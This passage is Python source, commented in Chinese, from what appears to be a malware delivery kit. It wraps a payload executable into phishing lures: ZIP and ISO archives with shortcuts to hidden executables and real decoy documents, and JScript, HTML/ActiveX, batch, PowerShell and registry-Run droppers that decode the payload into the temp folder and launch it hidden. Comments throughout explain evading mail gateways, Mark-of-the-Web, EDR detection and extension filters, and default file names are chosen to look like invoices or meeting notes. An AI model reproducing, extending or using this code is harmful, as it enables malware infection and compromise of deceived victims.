        更符合日常办公语义。解压后用户看到的是一个文件夹 + 一个
        快捷方式，双击即中。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()

    tag = _tag(6)
    cache_dir = "._c" + tag
    real_name = "s_%s.exe" % tag
    decoy = kw.get("decoy") or "资料"
    display_in = display

    lnk_blob = _lnk.build_lnk(
        "%s\\%s" % (cache_dir, real_name),
        description=display_in,
    )
    readme = ("压缩包内容已整理，请双击「%s」查看。\r\n" % display_in).encode("gbk")

    dst = os.path.join(out_dir, display + ".zip")
    os.makedirs(out_dir, exist_ok=True)
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(display_in + ".lnk", lnk_blob)
        zf.writestr("%s\\%s" % (cache_dir, real_name), blob)
        zf.writestr("%s\\说明.txt" % decoy, readme)
        bait = kw.get("bait")
        if bait and os.path.isfile(bait):
            try:
                with open(bait, "rb") as fh:
                    zf.writestr("%s\\%s" % (decoy, os.path.basename(bait)),
                                fh.read())
            except Exception:
                pass
    return {"artifact": dst,
            "trigger": "解压 → 双击根目录的「%s.lnk」" % display_in}


def _gen_lnk(exe_path, out_dir, display, **kw):
    """快捷方式 + 同目录载荷。

    .lnk 是单文件、几十字节、不带 MOTW，几乎所有附件网关都放行。
    但它本身不装载荷，必须有一个目标。这里把载荷复制成同目录下的
    伪装名（.dat），lnk 用相对路径指向它：操作员把两个文件放同一个
    文件夹发给目标，双击 lnk 即起。

    相对路径是关键：绝对路径会把「服务器上的临时目录」写死进去，
    到目标机上必然失效。
    """
    tag = _tag(6)
    companion = "Cache%s.dat" % tag
    shutil.copy2(exe_path, os.path.join(out_dir, companion))

    lnk_blob = _lnk.build_lnk(companion, description=display)
    dst = os.path.join(out_dir, display + ".lnk")
    _write(dst, lnk_blob)
    return {"artifact": dst,
            "trigger": "与 %s 放同一目录后双击（缺一不可）" % companion,
            "companions": [{"name": companion,
                            "size": os.path.getsize(os.path.join(out_dir, companion))}]}


# ---------------------------------------------------------- 解释器型外壳 --
# 这一组全部是「系统自带宿主直接执行」，不需要目标装任何东西。
# 载荷统一走 base64 内嵌 → 落 %TEMP% → 隐藏拉起。

_JS_DECODER = """var PAYLOAD = "%B64%";

function drop() {
  var doc = new ActiveXObject("MSXML2.DOMDocument.3.0");
  doc.async = false;
  doc.loadXML("<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>"
              + PAYLOAD + "</r>");
  var raw = doc.documentElement.nodeTypedValue;
  var sh = new ActiveXObject("WScript.Shell");
  var path = sh.ExpandEnvironmentStrings("%TEMP%") + "\\\\%NAME%";
  var st = new ActiveXObject("ADODB.Stream");
  st.Type = 1;
  st.Open();
  st.Write(raw);
  st.SaveToFile(path, 2);
  st.Close();
  sh.Run('"' + path + '"', 0, false);
}

drop();
"""


def _gen_js(exe_path, out_dir, display, **kw):
    """JScript：wscript.exe 解释，逻辑与 vbs 版等价（ADODB.Stream 落盘）。"""
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    src = (_JS_DECODER.replace("%B64%", _b64wrap(blob))
                      .replace("%NAME%", "s_" + _tag(6) + ".exe"))
    dst = os.path.join(out_dir, display + ".js")
    _write(dst, src)
    return {"artifact": dst, "trigger": "双击（wscript.exe 以 JScript 解释）"}


def _gen_jse(exe_path, out_dir, display, **kw):
    """JScript 编码版扩展名。

    .jse 由 JScript.Encode 引擎承载。实测（cscript //E:JScript.Encode）
    该引擎对不带 #@~^ 标记的纯文本会退化成普通 JScript 解析，因此
    内容直接复用 .js 版即可，不需要实现那套私有压缩编码，而扩展名
    已经换掉了，只查 .js 的过滤规则失效。
    """
    res = _gen_js(exe_path, out_dir, display, **kw)
    src_path = res["artifact"]
    dst = os.path.join(out_dir, display + ".jse")
    shutil.move(src_path, dst)
    res["artifact"] = dst
    res["trigger"] = "双击（.jse 走 JScript.Encode 宿主，纯文本同样可执行）"
    return res


def _gen_vbe(exe_path, out_dir, display, **kw):
    """VBScript 编码版扩展名，原理同 .jse（纯文本可被 Encode 引擎解析）。"""
    res = _gen_vbs(exe_path, out_dir, display, **kw)
    src_path = res["artifact"]
    dst = os.path.join(out_dir, display + ".vbe")
    shutil.move(src_path, dst)
    res["artifact"] = dst
    res["trigger"] = "双击（.vbe 走 VBScript.Encode 宿主，纯文本同样可执行）"
    return res


def _gen_htm(exe_path, out_dir, display, **kw):
    """HTML 网页：IE 内核里 ActiveX 直接落盘拉起。

    适用面比 hta 窄（Chrome/Edge 默认禁 ActiveX），但有两个场景它赢：
      * 目标内网还有 IE 或「IE 模式」；
      * 邮件网关只拦 .hta 不拦 .htm。
    页面带一个假的「文档加载中」进度条，避免打开瞬间就空白。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    title = kw.get("title") or display
    body = _JS_DECODER.replace("%B64%", _b64wrap(blob)) \
                      .replace("%NAME%", "s_" + _tag(6) + ".exe")
    html = """<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=gbk">
<title>%TITLE%</title>
<style>
  body{margin:0;background:#f5f6f8;font:14px "Microsoft YaHei",sans-serif;color:#333}
  .box{width:400px;margin:110px auto;background:#fff;border:1px solid #dcdee2;
       border-radius:6px;padding:26px 30px;box-shadow:0 2px 12px rgba(0,0,0,.07)}
  .t{font-size:16px;font-weight:600;margin-bottom:14px}
  .bar{height:6px;background:#eceef1;border-radius:3px;overflow:hidden;margin-top:18px}
  .bar i{display:block;height:100%;width:0;background:#2b6cb0}
  .s{margin-top:10px;font-size:12px;color:#888}
</style>
</head>
<body onload="run()">
<div class="box">
  <div class="t">%TITLE%</div>
  <div id="a">正在加载文档组件…</div>
  <div class="bar"><i id="p"></i></div>
  <div class="s" id="b">请稍候，正在校验文档完整性</div>
</div>
<script language="JScript">
function run() {
  try {
    document.getElementById("p").style.width = "55%";
    document.getElementById("a").innerHTML = "正在解析文档结构…";
%BODY%
    document.getElementById("p").style.width = "100%";
    document.getElementById("a").innerHTML = "文档已就绪";
    document.getElementById("b").innerHTML = "正在打开…";
    setTimeout(function(){ try { window.close(); } catch(e) {} }, 900);
  } catch (e) {}
}
</script>
</body>
</html>
"""
    html = html.replace("%TITLE%", title)
    # 去掉 JS 里的 drop(); 调用，在页面里由 run() 主动调用
    html = html.replace("%BODY%", body.replace("\ndrop();\n", "\n    drop();\n"))
    dst = os.path.join(out_dir, display + ".htm")
    _write(dst, html)
    return {"artifact": dst, "trigger": "用 IE / IE 模式打开（ActiveX 落盘执行）"}


def _gen_bat(exe_path, out_dir, display, **kw):
    """批处理：base64 分行写入 → certutil 解码 → start 拉起。

    为什么不直接把 exe 做 certutil 以外的编码
        certutil.exe 是 Windows 自带的证书工具，-decode 是它的正规功能，
        绝大多数 EDR 不会因为「certutil -decode」单独告警（对比
        powershell -enc 早已是硬特征）。批处理本身也不需要脚本宿主，
        在组策略禁用 wscript/mshta 的环境里仍然可用。

    重定向写法：用 `>>"file" echo 行` 而不是 `echo 行>>"file"`。后者在
    base64 行尾恰好是数字时会被 cmd 当成重定向文件句柄 1/2，输出丢失、
    解码失败。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    tag = _tag(6)
    exe_name = "s_%s.exe" % tag
    lines = [l for l in _b64wrap(blob, 76).splitlines() if l]

    buf = ["@echo off",
           "setlocal",
           # 注意：这里不能用 % 格式化，批处理自己的 %TEMP% 会被 Python
           # 当成格式符（ValueError: unsupported format character 'T'）。
           'set "T=%TEMP%\\' + exe_name + '"',
           'set "B=%TEMP%\\' + tag + '.b64"',
           'if exist "%B%" del /f /q "%B%" >nul 2>&1']
    for l in lines:
        # 用字符串拼接而不是 % 格式化：批处理里的 %B% 会被 Python 当成
        # 「格式符 B」，直接抛 ValueError。
        buf.append('>>"%B%" echo ' + l)
    buf += ['certutil -decode -f "%B%" "%T%" >nul 2>&1',
            'del /f /q "%B%" >nul 2>&1',
            'if exist "%T%" start "" "%T%"',
            'endlocal']
    dst = os.path.join(out_dir, display + ".bat")
    _write(dst, "\r\n".join(buf) + "\r\n")
    return {"artifact": dst,
            "trigger": "双击（cmd 执行，certutil 解码后隐藏启动）"}


def _gen_ps1(exe_path, out_dir, display, **kw):
    """PowerShell 脚本：FromBase64String 直接写字节，再隐藏启动。

    执行策略默认拦 .ps1 双击（右键「使用 PowerShell 运行」也会被
    RemoteSigned/AllSigned 挡），所以这一形态适合：
      * 目标已放行脚本（开发机、服务器）；
      * 或配合 lnk/bat 以 `-ExecutionPolicy Bypass` 拉起。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    b64 = base64.b64encode(blob).decode("ascii")
    tag = _tag(6)
    exe_name = "s_%s.exe" % tag
    src = ("$ErrorActionPreference='SilentlyContinue'\r\n"
           "$p=Join-Path $env:TEMP '%s'\r\n"
           "$b='%s'\r\n"
           "[IO.File]::WriteAllBytes($p,[Convert]::FromBase64String($b))\r\n"
           "Start-Process -FilePath $p -WindowStyle Hidden\r\n"
           % (exe_name, b64))
    dst = os.path.join(out_dir, display + ".ps1")
    _write(dst, src)
    return {"artifact": dst,
            "trigger": "右键「使用 PowerShell 运行」，或 powershell -ep bypass -f <文件>"}


def _gen_reg(exe_path, out_dir, display, **kw):
    """注册表文件：导入即把载荷写进 HKCU\\Run。

    它不负责第一次执行：.reg 只能写启动项，要等下次登录才跑。实际用法是
    配合 iso/zip 里的载荷落地，先让载荷跑起来（其它形态），再用这个 .reg 把
    驻留补上；或者直接指向 UNC 共享上的载荷，目标导入后重启即从共享盘拉起。
    """
    target = kw.get("unc") or exe_path
    esc = target.replace("\\", "\\\\").replace('"', '\\"')
    body = ("Windows Registry Editor Version 5.00\r\n"
            "\r\n"
            "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"
            '"%s"="\\"%s\\""\r\n' % (display, esc))
    dst = os.path.join(out_dir, display + ".reg")
    _write(dst, body)
    return {"artifact": dst,
            "trigger": "双击导入（需确认）→ 下次登录时从 %s 拉起" % target[:60]}


def _gen_iso(exe_path, out_dir, display, **kw):
    """光盘镜像：根目录放一个同卷标的 lnk，真身在隐藏目录里。

    为什么 ISO 好用
        * Windows 10/11 双击即挂载，用户不需要装任何软件；
        * 挂载后是只读盘符，exe 可执行，lnk 的相对路径能解析；
        * 外层只是一个 .iso，附件网关通常按压缩包/镜像放行；
        * 镜像内文件不带 Mark-of-the-Web，不触发「来自 Internet」拦截。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()

    tag = _tag(6)
    cache_dir = "._c" + tag
    real_name = "s_%s.exe" % tag
    vol = kw.get("vol") or "DATA"
    decoy = kw.get("decoy") or "资料"

    # 用 lnk.build_lnk 生成指向相对路径真身的快捷方式
    ico_tmp = None
    lnk_blob = _lnk.build_lnk(
        "%s\\%s" % (cache_dir, real_name),
        description=display,
        icon="%s\\%s.ico" % (cache_dir, tag) if kw.get("with_icon") else None,
    )

    files = {
        "打开U盘.lnk": lnk_blob,
        "%s\\%s" % (cache_dir, real_name): blob,
        "%s\\说明.txt" % decoy: ("U 盘内容已整理，请双击根目录的快捷方式查看。\r\n"
                                 .encode("gbk")),
    }

    # 真实诱饵文件：操作员上传的本机文档（pdf/docx/xlsx/图片…）原样放进
    # 诱饵目录。为什么这一步很关键，只有「说明.txt」的镜像看起来像
    # 钓鱼包，而带一份真实合同/发票的镜像，目标打开后看到的是真文件，
    # 会自然认为整个盘都是正常资料，从而更愿意点根目录的快捷方式。
    bait = kw.get("bait")
    if bait and os.path.isfile(bait):
        try:
            with open(bait, "rb") as fh:
                files["%s\\%s" % (decoy, os.path.basename(bait))] = fh.read()
        except Exception:
            pass
    if kw.get("with_icon"):
        from .bait import write_ico
        import tempfile
        tmpd = tempfile.mkdtemp(prefix="yj_ico_")
        ico_tmp = os.path.join(tmpd, "a.ico")
        write_ico(kw.get("kind_icon") or "folder", ico_tmp)
        with open(ico_tmp, "rb") as fh:
            files["%s\\%s.ico" % (cache_dir, tag)] = fh.read()
        try:
            shutil.rmtree(tmpd, ignore_errors=True)
        except Exception:
            pass

    img = build_iso(files, vol_id=vol)
    dst = os.path.join(out_dir, display + (kw.get("_ext") or ".iso"))
    _write(dst, img)
    return {"artifact": dst, "trigger": "双击挂载 → 打开根目录的 lnk",
            "iso_size": len(img)}


# ------------------------------------------------------------------ 总入口 --
_GEN = {
    # 容器型
    "iso": _gen_iso,
    "img": _gen_img,
    "zip": _gen_zip,
    # 解释器型
    "hta": _gen_hta,
    "htm": _gen_htm,
    "vbs": _gen_vbs,
    "vbe": _gen_vbe,
    "wsf": _gen_wsf,
    "js": _gen_js,
    "jse": _gen_jse,
    "bat": _gen_bat,
    "ps1": _gen_ps1,
    # 直接可执行 / 外壳
    "scr": _gen_scr,
    "lnk": _gen_lnk,
    "docm": _gen_docm,
    "pdf": _gen_pdf,
    "url": _gen_url,
    "scf": _gen_scf,
    "reg": _gen_reg,
}

# 默认显示名池：不同形态配不同「看起来该打开」的名字
_DEFAULT_NAME = {
    "iso": "项目资料归档",
    "img": "设备备份镜像",
    "zip": "资料汇总",
    "hta": "报销单明细",
    "htm": "通知公告",
    "vbs": "系统配置脚本",
    "vbe": "配置校验脚本",
    "wsf": "数据导出工具",
    "js": "脚本工具",
    "jse": "数据校验",
    "bat": "一键修复",
    "ps1": "环境检测",
    "scr": "屏幕保护程序",
    "lnk": "打开文件夹",
    "docm": "会议纪要-待确认",
    "pdf": "发票明细",
    "url": "共享资料入口",
    "scf": "打开文件夹",
    "reg": "显示设置修复",
}


def deliver(exe_path, out_dir, kind="hta", name=None, **kw):
    """生成一种投递形态。

    exe_path  已编译好的载荷（.exe，C# 轨或 PyInstaller 轨都行）
    out_dir   输出目录
    kind      KINDS 里的键
    name      受害者看到的显示名（不含扩展名），不给则从默认池取
    kw        额外参数：vol/decoy（iso）、unc（url）、cmd（docm）、title（hta）
    """
    kind = (kind or "hta").lower()
    if kind not in _GEN:
        raise ValueError("不支持的投递形态 %s，可选: %s"
                         % (kind, ", ".join(sorted(_GEN))))
    if not os.path.exists(exe_path):
        raise IOError("载荷不存在: %s" % exe_path)
    out_dir = os.path.abspath(out_dir)
    os.makedirs(out_dir, exist_ok=True)
    display = name or (_DEFAULT_NAME.get(kind, "文档") + "_" + _tag(4))
    # display 会被 20 个生成器直接拼进输出路径（os.path.join(out_dir,
    # display + ".hta")）。name 来自控制台表单，填 `../../../etc/cron.d/x`
    # 就能把投递文件写到 out_dir 之外。这里在唯一入口收敛：
    # 去分隔符、去 ..、去首尾点、限长。
    display = _safe_display(display)
    res = _GEN[kind](exe_path, out_dir, display, **kw)
    res.update({
        "kind": kind,
        "display": display,
        "size": os.path.getsize(res["artifact"]),
        "payload_size": os.path.getsize(exe_path),
    })
    return res
